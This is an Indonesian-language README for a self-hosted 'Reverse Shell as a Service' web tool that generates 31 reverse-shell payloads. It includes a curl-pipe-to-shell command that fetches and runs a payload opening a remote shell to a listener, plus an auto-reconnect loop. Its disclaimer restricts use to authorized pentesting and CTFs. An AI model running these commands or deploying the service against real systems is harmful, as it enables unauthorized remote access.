# Reverse Shell as a Service — Hono + Bun Edition

Rewrite of [lukechilds/reverse-shell](https://github.com/lukechilds/reverse-shell) ke **Hono (TypeScript)** dengan **Bun** sebagai runtime — ringan, super cepat, dan bisa dijalankan di **Cloudflare Workers / Pages**, Node.js, Deno, maupun Bun.

> ⚠️ **Disclaimer**: hanya untuk penetration testing yang sah, CTF, dan edukasi keamanan pada sistem yang Anda miliki atau punya izin tertulis.

## Fitur

- ⚡ **Hono** — framework web ultra-cepat, satu codebase untuk semua runtime (Bun/Node/Deno/Cloudflare edge).
- 🌐 **31 payload** dalam **19 bahasa/tool**: Bash (TCP/UDP/fd), Netcat (varian `-e`, `-c`, FIFO, SSL), Ncat, Socat (pty & SSL), Python 2/3 (TCP & PTY), PHP, Perl, Ruby, Node.js, PowerShell (TCP & UDP), Java, Lua, Go, OpenSSL, Awk, Telnet, CSH, Msfvenom.
- 🤖 **Auto-detect** seperti service aslinya: `curl https://host/IP:PORT | sh` akan mendeteksi interpreter yang tersedia di target dan memilih payload yang cocok.
- 🖥️ **UI interaktif**: filter per bahasa, copy sekali klik, endpoint `raw`.
- 🔌 **JSON API**: `/api/payloads?ip=1.2.3.4&port=1337&lang=python`.

## API

| Endpoint | Deskripsi |
|---|---|
| `GET /` | Halaman UI interaktif |
| `GET /<ip>:<port>` | Script auto-detect (raw text) — `curl … \| sh` |
| `GET /payload/:id?ip=&port=` | Payload mentah untuk satu bahasa |
| `GET /api/payloads?ip=&port=&lang=` | Semua payload dalam JSON |
| `GET /health` | Health check |

## Menjalankan

### Bun (utama, paling cepat)

```sh
bun install
bun run dev        # dev server dengan hot reload
```

### Node.js juga bisa

```sh
bun install
node --experimental-strip-types src/index.ts
```

### Cloudflare Workers

```sh
bun install
bunx wrangler dev      # uji lokal
bunx wrangler deploy   # deploy ke workers.dev
```

`wrangler.toml` sudah disertakan (`nodejs_compat_v2`). Untuk **Cloudflare Pages**, gunakan advanced mode dengan `main` mengarah ke `src/index.ts` — Hono berjalan tanpa perubahan kode.

## Cara pakai (di sistem dengan izin)

```sh
# 1. Listener di mesin Anda
nc -l 1337

# 2. Di target (authorized)
curl https://your-worker.workers.dev/10.10.10.10:1337 | sh

# Auto-reconnect:
while true; do curl https://your-worker.workers.dev/10.10.10.10:1337 | sh; sleep 5; done
```

## Struktur

```
src/
├── index.ts     # Routing Hono + endpoint RSaaS + auto-detect script
├── payloads.ts  # 31 template payload (tambahkan bahasa baru di sini)
└── ui.ts        # UI HTML (self-contained, tanpa build step)
```

Menambah bahasa baru cukup tambahkan satu entri `p(...)` di `src/payloads.ts` — UI dan API otomatis mengikutinya.

## Lisensi

MIT. Project asli oleh Luke Childs.
